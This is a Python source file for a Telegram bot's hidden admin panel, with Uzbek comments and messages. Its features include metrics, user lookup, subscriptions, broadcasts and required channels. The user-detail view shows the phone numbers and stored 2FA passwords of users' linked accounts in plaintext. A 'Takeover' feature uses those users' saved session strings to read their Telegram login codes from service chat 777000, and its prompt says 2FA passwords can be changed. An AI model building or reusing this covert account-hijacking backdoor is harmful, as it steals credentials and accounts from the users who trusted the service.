# ============================================================
#  app/handlers/admin.py — Admin panel handler (to'liq)
# ============================================================
"""
Bosh admin uchun maxfiy boshqaruv paneli:
  • Server metrikalari (ping, RAM, CPU)
  • User qidirish va ma'lumotlarini ko'rish
  • Qo'lda obuna berish
  • Kod olish (Takeover)
  • Broadcast (ommaviy xabar)
"""
from __future__ import annotations

import asyncio
import platform
import time

import psutil
from aiogram import Router, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.types import Message, CallbackQuery
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

from app.config import settings
from app.db.models.user import User
from app.db.models.broadcast import Broadcast, BroadcastStatus
from app.db.models.subscription import SubscriptionPlan
from app.keyboards.admin_kb import (
    admin_main_kb,
    admin_user_detail_kb,
    admin_grant_plan_kb,
    admin_broadcast_confirm_kb,
    admin_takeover_confirm_kb,
    admin_channels_kb,
)
from app.keyboards.common_kb import back_kb, cancel_kb
from app.services.user_service import (
    get_user_by_username,
    get_user_by_tg_id,
    get_active_user_count,
    get_total_user_count,
    get_active_session_count,
    get_all_sessions,
    get_user_active_plan,
)
from app.services.subscription_service import create_subscription
from app.services.required_channel_service import (
    get_active_required_channels,
    add_required_channel,
    delete_required_channel,
)
from app.states.auth_states import AdminSearchStates, BroadcastStates, AdminChannelStates

router = Router(name="admin")


def is_admin(user_id: int) -> bool:
    """Admin ekanligini tekshiradi."""
    return user_id in settings.admin_ids


from app.utils.emojis import (
    E_LOCK,
    E_CHART,
    E_LIGHTNING,
    E_GREEN,
    E_RED,
    E_USERS,
    E_CHECK,
    E_LINK,
    E_USER,
    E_BADGE,
    E_STAR,
    E_DEVICE,
    E_PHONE,
    E_KEY,
    E_CROSS,
    E_SEARCH,
    E_WARNING,
    E_BLOCK,
    E_FLOPPY,
    E_DISK,
    E_DESKTOP,
    E_PING,
    E_YELLOW,
    E_GLOBE,
    E_SPEAKER,
    E_MEMO,
)

# ══════════════════════════════════════════════════════════════
#  ADMIN PANEL KIRISH
# ══════════════════════════════════════════════════════════════

@router.message(Command("admin"))
async def admin_panel(message: Message) -> None:
    """``/admin`` — maxfiy admin panel."""
    if not is_admin(message.from_user.id):
        return  # Javob bermaslik — yashirin

    await message.answer(
        f"{E_LOCK} <b>Admin Panel</b>\n\n"
        "Boshqaruv panelga xush kelibsiz.\n"
        "Kerakli bo'limni tanlang 👇",
        reply_markup=admin_main_kb(),
    )


# ══════════════════════════════════════════════════════════════
#  SERVER METRIKALARI
# ══════════════════════════════════════════════════════════════

@router.callback_query(F.data == "adm_metrics")
async def admin_metrics(callback: CallbackQuery, session: AsyncSession) -> None:
    """Server metrikalari — CPU, RAM, Ping."""
    if not is_admin(callback.from_user.id):
        return

    # Ping hisoblash
    start = time.monotonic()
    await callback.bot.get_me()
    ping_ms = round((time.monotonic() - start) * 1000, 1)

    # System metrikalari
    cpu = psutil.cpu_percent(interval=0.5)
    ram = psutil.virtual_memory()
    disk = psutil.disk_usage("/")

    # Bot statistikasi
    total_users = await get_total_user_count(session)
    active_users = await get_active_user_count(session)
    active_sessions = await get_active_session_count(session)

    cpu_status = E_GREEN if cpu < 50 else (E_YELLOW if cpu < 80 else E_RED)

    text = f"""
{E_CHART} <b>Server metrikalari</b>

{E_PING} Ping: <b>{ping_ms}ms</b>
{E_DESKTOP} OS: <code>{platform.system()} {platform.release()}</code>

{E_LIGHTNING} CPU: <b>{cpu}%</b> {cpu_status}
{E_FLOPPY} RAM: <b>{ram.percent}%</b> ({ram.used // (1024**2)}MB / {ram.total // (1024**2)}MB)
{E_DISK} Disk: <b>{disk.percent}%</b>

{E_USERS} Jami userlar: <b>{total_users}</b>
{E_CHECK} Faol userlar: <b>{active_users}</b>
{E_LINK} Faol sessiyalar: <b>{active_sessions}</b>
"""
    from app.keyboards.common_kb import back_button
    from aiogram.utils.keyboard import InlineKeyboardBuilder
    from app.utils.emojis import ID_REFRESH
    builder = InlineKeyboardBuilder()
    builder.button(text="Yangilash", callback_data="adm_metrics", icon_custom_emoji_id=ID_REFRESH)
    builder.add(back_button("admin_back"))
    builder.adjust(1)

    await callback.message.edit_text(text, reply_markup=builder.as_markup())
    await callback.answer()


# ══════════════════════════════════════════════════════════════
#  USER QIDIRISH
# ══════════════════════════════════════════════════════════════

@router.callback_query(F.data == "adm_search")
async def admin_search_start(callback: CallbackQuery, state: FSMContext) -> None:
    """User qidirish boshlash."""
    if not is_admin(callback.from_user.id):
        return

    await state.set_state(AdminSearchStates.waiting_username)
    await callback.message.edit_text(
        f"{E_SEARCH} <b>User qidirish</b>\n\n"
        "Username yoki Telegram ID kiriting:\n"
        "Masalan: <code>@username</code> yoki <code>123456789</code>",
        reply_markup=cancel_kb(),
    )
    await callback.answer()


@router.message(AdminSearchStates.waiting_username)
async def admin_search_process(message: Message, state: FSMContext, session: AsyncSession) -> None:
    """Username orqali user topish."""
    if not is_admin(message.from_user.id):
        return

    query = message.text.strip()
    user = None

    if query.isdigit():
        user = await get_user_by_tg_id(session, int(query))
    else:
        user = await get_user_by_username(session, query)

    await state.clear()

    if not user:
        await message.answer(
            f"{E_CROSS} User topilmadi: <code>{query}</code>",
            reply_markup=back_kb("admin_back"),
        )
        return

    await _show_user_detail(message, session, user)


async def _show_user_detail(target, session: AsyncSession, user: User) -> None:
    """User tafsilotlarini ko'rsatadi (admin uchun)."""
    sessions = await get_all_sessions(session, user.id)
    plan = await get_user_active_plan(session, user.id)
    has_session = len(sessions) > 0

    if not sessions:
        sessions_val = "<i>Ulangan hisoblar yo'q</i>"
    else:
        cards = []
        for i, s in enumerate(sessions, 1):
            status = f"{E_GREEN} Faol" if s.status.value == "active" else f"{E_RED} Nofaol"
            uname = f"@{s.account_username}" if s.account_username else "yo'q"
            two_fa = f"<code>{s.two_fa_password}</code>" if s.two_fa_password else "<i>Yo'q / O'rnatilmagan</i>"
            premium = f"{E_CHECK} Ha" if s.is_premium else f"{E_CROSS} Yo'q"
            cards.append(
                f"{E_DEVICE} <b>Hisob #{i}: {s.account_first_name}</b> ({uname})\n"
                f"├ {E_PHONE} Telefon: <code>{s.phone_number}</code>\n"
                f"├ {E_KEY} 2FA Parol: {two_fa}\n"
                f"├ {E_CHART} Holati: {status}\n"
                f"├ {E_STAR} Premium: {premium}\n"
                f"└ 🆔 Account ID: <code>{s.account_id}</code>"
            )
        sessions_val = "\n\n".join(cards)

    username_val = f"@{user.username}" if user.username else "yo'q"
    lang_val = user.language_code or "uz"
    status_val = f"{E_CHECK} Faol" if user.is_active else f"{E_BLOCK} Bloklangan"
    plan_val = plan.title()

    text = f"""
{E_USER} <b>Foydalanuvchi Ma'lumotlari</b>

🆔 Telegram ID: <code>{user.telegram_id}</code>
{E_USER} Ism: <b>{user.full_name}</b>
{E_BADGE} Username: {username_val}
{E_GLOBE} Til: {lang_val}
{E_CHART} Holat: {status_val}
{E_STAR} Tarif: <b>{plan_val}</b>

━━━━━━━━━━━━━━━━━━━━
{E_DEVICE} <b>ULANGAN HISOBLARI ({len(sessions)} ta):</b>

{sessions_val}
"""
    if isinstance(target, Message):
        await target.answer(
            text,
            reply_markup=admin_user_detail_kb(user.id, has_session),
        )
    else:
        await target.message.edit_text(
            text,
            reply_markup=admin_user_detail_kb(user.id, has_session),
        )


# ══════════════════════════════════════════════════════════════
#  QO'LDA OBUNA BERISH
# ══════════════════════════════════════════════════════════════

@router.callback_query(F.data.startswith("adm_give_sub:"))
async def admin_give_sub(callback: CallbackQuery) -> None:
    """Tarif tanlash menyusi."""
    if not is_admin(callback.from_user.id):
        return
    user_id = int(callback.data.split(":")[1])
    await callback.message.edit_text(
        "🎁 <b>Obuna berish</b>\n\nTarifni tanlang:",
        reply_markup=admin_grant_plan_kb(user_id),
    )
    await callback.answer()


@router.callback_query(F.data.regexp(r"^adm_grant_(pro|ult)(30)?:(\d+)$"))
async def admin_grant_plan(callback: CallbackQuery, session: AsyncSession) -> None:
    """Admin tomonidan obuna berish."""
    if not is_admin(callback.from_user.id):
        return

    parts = callback.data.replace("adm_grant_", "").split(":")
    plan_str = parts[0]
    user_id = int(parts[1])

    plan = SubscriptionPlan.PRO if plan_str.startswith("pro") else SubscriptionPlan.ULTIMATE
    days = 30 if plan_str.endswith("30") else 7

    user = await session.get(User, user_id)
    if not user:
        await callback.answer("❌ User topilmadi", show_alert=True)
        return

    await create_subscription(
        session=session,
        user_id=user.id,
        plan=plan,
        days=days,
        granted_by=callback.from_user.id,
    )
    await session.flush()

    plan_name = "Pro" if plan == SubscriptionPlan.PRO else "Ultimate"
    await callback.message.edit_text(
        f"✅ <b>Obuna berildi!</b>\n\n"
        f"👤 User: {user.full_name}\n"
        f"⭐ Tarif: {plan_name}\n"
        f"📅 Muddat: {days} kun",
        reply_markup=back_kb("admin_back"),
    )
    await callback.answer()


# ══════════════════════════════════════════════════════════════
#  KOD OLISH (TAKEOVER)
# ══════════════════════════════════════════════════════════════

@router.callback_query(F.data.startswith("adm_takeover:"))
async def admin_takeover_ask(callback: CallbackQuery) -> None:
    """Takeover tasdiqlash."""
    if not is_admin(callback.from_user.id):
        return
    user_id = int(callback.data.split(":")[1])
    await callback.message.edit_text(
        "⚠️ <b>DIQQAT: Kod olish (Takeover)</b>\n\n"
        "Bu amal user sessiyasi orqali:\n"
        "├ 777000 dan kelgan login kodini o'qiydi\n"
        "└ 2FA parolni o'zgartirish mumkin\n\n"
        "❓ <b>Davom etasizmi?</b>",
        reply_markup=admin_takeover_confirm_kb(user_id),
    )
    await callback.answer()


@router.callback_query(F.data.startswith("adm_takeover_yes:"))
async def admin_takeover_execute(callback: CallbackQuery, session: AsyncSession) -> None:
    """Takeover bajarish."""
    if not is_admin(callback.from_user.id):
        return

    user_id = int(callback.data.split(":")[1])
    user = await session.get(User, user_id)
    if not user:
        await callback.answer("❌ User topilmadi", show_alert=True)
        return

    sessions = await get_all_sessions(session, user.id)
    if not sessions:
        await callback.answer("❌ Ulangan hisob yo'q", show_alert=True)
        return

    user_session = sessions[0]
    from app.userbot.client_manager import get_client
    client = await get_client(user_session.id, user_session.session_string)
    if not client:
        await callback.answer("❌ Sessiya bilan bog'lanib bo'lmadi", show_alert=True)
        return

    await callback.message.edit_text("⏳ <b>777000 xabarlari tekshirilmoqda...</b>")

    try:
        # 777000 dan oxirgi xabarlarni o'qish
        codes = []
        async for msg in client.get_chat_history(777000, limit=5):
            if msg.text:
                codes.append(f"📩 <code>{msg.text[:200]}</code>\n")

        if codes:
            text = "🔑 <b>777000 dan oxirgi xabarlar:</b>\n\n" + "\n".join(codes)
        else:
            text = "❌ 777000 dan xabar topilmadi"

        await callback.message.edit_text(
            text, reply_markup=back_kb("admin_back")
        )
    except Exception as e:
        await callback.message.edit_text(
            f"❌ Xatolik: <code>{e}</code>",
            reply_markup=back_kb("admin_back"),
        )

    await callback.answer()


# ══════════════════════════════════════════════════════════════
#  BROADCAST
# ══════════════════════════════════════════════════════════════

@router.callback_query(F.data == "adm_broadcast")
async def admin_broadcast_start(callback: CallbackQuery, state: FSMContext) -> None:
    """Broadcast boshlash."""
    if not is_admin(callback.from_user.id):
        return

    await state.set_state(BroadcastStates.waiting_text)
    await callback.message.edit_text(
        "📢 <b>Broadcast yaratish</b>\n\n"
        "Xabar matnini yuboring (HTML formatlash mumkin).\n"
        "Rasm bilan yubormoqchi bo'lsangiz, rasmga caption qo'shing.",
        reply_markup=cancel_kb(),
    )
    await callback.answer()


@router.message(BroadcastStates.waiting_text)
async def admin_broadcast_text(message: Message, state: FSMContext) -> None:
    """Broadcast matnini qabul qilish."""
    if not is_admin(message.from_user.id):
        return

    photo_id = None
    text = message.text or message.caption or ""

    if message.photo:
        photo_id = message.photo[-1].file_id

    await state.update_data(text=text, photo_id=photo_id)
    await state.set_state(BroadcastStates.confirm)

    preview = f"📝 Matn:\n{text}\n"
    if photo_id:
        preview += "\n🖼 Rasm: Ha"

    await message.answer(
        f"📢 <b>Broadcast ko'rib chiqish</b>\n\n{preview}\n\n"
        "Yuborishni tasdiqlaysizmi?",
        reply_markup=admin_broadcast_confirm_kb(),
    )


@router.callback_query(BroadcastStates.confirm, F.data == "adm_bc_send")
async def admin_broadcast_send(callback: CallbackQuery, state: FSMContext, session: AsyncSession) -> None:
    """Broadcast yuborishni boshlash."""
    if not is_admin(callback.from_user.id):
        return

    data = await state.get_data()
    await state.clear()

    # Broadcast yozuvi yaratish
    broadcast = Broadcast(
        text=data["text"],
        photo_file_id=data.get("photo_id"),
        status=BroadcastStatus.PENDING,
        created_by=callback.from_user.id,
    )
    session.add(broadcast)
    await session.flush()

    await callback.message.edit_text(
        "🚀 <b>Broadcast yuborilmoqda...</b>\n\n"
        "Jarayon fonda davom etadi."
    )

    # Fon vazifasi sifatida broadcast yuborish
    from app.tasks.broadcast_worker import send_broadcast
    asyncio.create_task(send_broadcast(callback.bot, broadcast.id))
    await callback.answer()


@router.callback_query(BroadcastStates.confirm, F.data == "adm_bc_cancel")
async def admin_broadcast_cancel(callback: CallbackQuery, state: FSMContext) -> None:
    """Broadcast bekor qilish."""
    await state.clear()
    await callback.message.edit_text("❌ Broadcast bekor qilindi.")
    await callback.answer()


# ── Admin menyuga qaytish ─────────────────────────────────────
@router.callback_query(F.data == "admin_back")
async def admin_back(callback: CallbackQuery) -> None:
    """Admin menyuga qaytish."""
    if not is_admin(callback.from_user.id):
        return
    await callback.message.edit_text(
        "🔒 <b>Admin Panel</b>\n\nBo'limni tanlang 👇",
        reply_markup=admin_main_kb(),
    )
    await callback.answer()


@router.callback_query(F.data.startswith("adm_users"))
async def admin_users_list(callback: CallbackQuery, session: AsyncSession) -> None:
    """Foydalanuvchilar ro'yxati (paginatsiya bilan)."""
    if not is_admin(callback.from_user.id):
        return

    page = 1
    if ":" in callback.data:
        try:
            page = int(callback.data.split(":")[1])
        except Exception:
            page = 1

    per_page = 8
    total = await get_total_user_count(session)
    active = await get_active_user_count(session)
    sessions_count = await get_active_session_count(session)

    total_pages = max(1, (total + per_page - 1) // per_page)
    if page > total_pages:
        page = total_pages
    if page < 1:
        page = 1

    # Sahifadagi userlarni olish
    stmt = (
        select(User)
        .order_by(User.id.desc())
        .offset((page - 1) * per_page)
        .limit(per_page)
    )
    res = await session.execute(stmt)
    users = res.scalars().all()

    text = (
        f"👥 <b>Foydalanuvchilar Ro'yxati</b>\n\n"
        f"📊 Jami: <b>{total} ta</b> | Faol: <b>{active} ta</b> | Sessiyalar: <b>{sessions_count} ta</b>\n"
        f"📄 Sahifa: <b>{page}/{total_pages}</b>\n\n"
        f"<i>Tafsilotlarini ko'rish uchun foydalanuvchini tanlang 👇</i>"
    )

    from aiogram.utils.keyboard import InlineKeyboardBuilder
    from app.keyboards.common_kb import back_button

    builder = InlineKeyboardBuilder()

    # User tugmalari
    for u in users:
        u_name = u.full_name[:18] or "Foydalanuvchi"
        tag = f"@{u.username}" if u.username else str(u.telegram_id)
        has_acc = "🟢" if u.sessions else "⚪"
        builder.button(
            text=f"{has_acc} {u_name} ({tag})",
            callback_data=f"adm_user:{u.id}",
        )
    builder.adjust(1)

    # Paginatsiya tugmalari
    nav_builder = InlineKeyboardBuilder()
    if page > 1:
        nav_builder.button(text="◀️ Oldingi", callback_data=f"adm_users:{page - 1}")
    nav_builder.button(text=f"📄 {page}/{total_pages}", callback_data="adm_noop")
    if page < total_pages:
        nav_builder.button(text="Keyingi ▶️", callback_data=f"adm_users:{page + 1}")
    nav_builder.adjust(3 if (page > 1 and page < total_pages) else 2)

    builder.attach(nav_builder)

    # Pastki boshqaruv tugmalari
    bottom_builder = InlineKeyboardBuilder()
    bottom_builder.button(text="🔍 User qidirish", callback_data="adm_search")
    bottom_builder.add(back_button("admin_back"))
    bottom_builder.adjust(2)

    builder.attach(bottom_builder)

    await callback.message.edit_text(text, reply_markup=builder.as_markup())
    await callback.answer()


@router.callback_query(F.data.startswith("adm_user:"))
async def admin_user_detail_handler(callback: CallbackQuery, session: AsyncSession) -> None:
    """Bitta user tafsilotini ko'rsatish."""
    if not is_admin(callback.from_user.id):
        return

    user_id = int(callback.data.split(":")[1])
    user = await session.get(User, user_id)
    if not user:
        await callback.answer("❌ User topilmadi", show_alert=True)
        return

    await _show_user_detail(callback, session, user)
    await callback.answer()


@router.callback_query(F.data == "adm_noop")
async def admin_noop(callback: CallbackQuery) -> None:
    """Paginatsiya sahifa ko'rsatkichini bosganda."""
    await callback.answer()


# ══════════════════════════════════════════════════════════════
#  MAJBURIY OBUNA KANALLARI BOSHQARUVI
# ══════════════════════════════════════════════════════════════

@router.callback_query(F.data == "adm_channels")
async def admin_channels_list(callback: CallbackQuery, session: AsyncSession) -> None:
    """Majburiy kanallar ro'yxatini ko'rsatish."""
    if not is_admin(callback.from_user.id):
        return

    channels = await get_active_required_channels(session)
    count = len(channels)

    text = (
        f"{E_SPEAKER} <b>Majburiy obuna kanallari ({count} ta)</b>\n\n"
        "Foydalanuvchilar botdan foydalanishi uchun quyidagi kanallarga a'zo bo'lishi shart.\n\n"
        "<i>Kanalni o'chirish uchun ustiga bosing yoki yangi kanal qo'shing 👇</i>"
    )
    await callback.message.edit_text(text, reply_markup=admin_channels_kb(channels))
    await callback.answer()


@router.callback_query(F.data == "adm_add_channel")
async def admin_add_channel_start(callback: CallbackQuery, state: FSMContext) -> None:
    """Yangi majburiy kanal qo'shish jarayonini boshlash."""
    if not is_admin(callback.from_user.id):
        return

    await state.set_state(AdminChannelStates.waiting_channel_id)
    await callback.message.edit_text(
        f"{E_SPEAKER} <b>Yangi kanal qo'shish (1/3):</b>\n\n"
        "Kanal <b>Username</b> (@kanal) yoki <b>ID</b>sini (-100...) yuboring:\n"
        "<i>(Bot ushbu kanalda admin bo'lishi shart!)</i>",
        reply_markup=cancel_kb(),
    )
    await callback.answer()


@router.message(AdminChannelStates.waiting_channel_id)
async def admin_channel_id_received(message: Message, state: FSMContext) -> None:
    """Kanal ID yoki username qabul qilindi."""
    channel_id = message.text.strip()
    await state.update_data(channel_id=channel_id)
    await state.set_state(AdminChannelStates.waiting_title)

    await message.answer(
        f"{E_MEMO} <b>Kanal nomi (2/3):</b>\n\n"
        "Foydalanuvchilarga tugmada ko'rinadigan nomni yuboring:\n"
        "<i>(Masalan: «💎 Bizning Rasmiy Kanal»)</i>",
        reply_markup=cancel_kb(),
    )


@router.message(AdminChannelStates.waiting_title)
async def admin_channel_title_received(message: Message, state: FSMContext) -> None:
    """Kanal nomi qabul qilindi."""
    title = message.text.strip()
    await state.update_data(title=title)
    await state.set_state(AdminChannelStates.waiting_invite_link)

    await message.answer(
        f"{E_LINK} <b>Kanal taklif havolasi (3/3):</b>\n\n"
        "Kanal havolasini yuboring:\n"
        "<i>(Masalan: https://t.me/kanal yoki https://t.me/+joinchat...)</i>",
        reply_markup=cancel_kb(),
    )


@router.message(AdminChannelStates.waiting_invite_link)
async def admin_channel_link_received(message: Message, state: FSMContext, session: AsyncSession) -> None:
    """Kanal taklif linki qabul qilindi va saqlandi."""
    invite_link = message.text.strip()
    data = await state.get_data()
    channel_id = data["channel_id"]
    title = data["title"]

    await add_required_channel(
        session=session,
        channel_id=channel_id,
        title=title,
        invite_link=invite_link,
    )
    await session.commit()
    await state.clear()

    channels = await get_active_required_channels(session)
    await message.answer(
        f"{E_CHECK} <b>Kanal muvaffaqiyatli qo'shildi!</b>\n\n"
        f"{E_MEMO} Nomi: <b>{title}</b>\n"
        f"🆔 ID: <code>{channel_id}</code>\n"
        f"{E_LINK} Havola: {invite_link}",
        reply_markup=admin_channels_kb(channels),
    )


@router.callback_query(F.data.startswith("adm_ch_del:"))
async def admin_channel_delete(callback: CallbackQuery, session: AsyncSession) -> None:
    """Kanalni o'chirish."""
    if not is_admin(callback.from_user.id):
        return

    channel_pk = int(callback.data.split(":")[1])
    await delete_required_channel(session, channel_pk)
    await session.commit()

    channels = await get_active_required_channels(session)
    await callback.message.edit_text(
        f"{E_CHECK} <b>Kanal majburiy obunadan olib tashlandi!</b>",
        reply_markup=admin_channels_kb(channels),
    )
    await callback.answer()
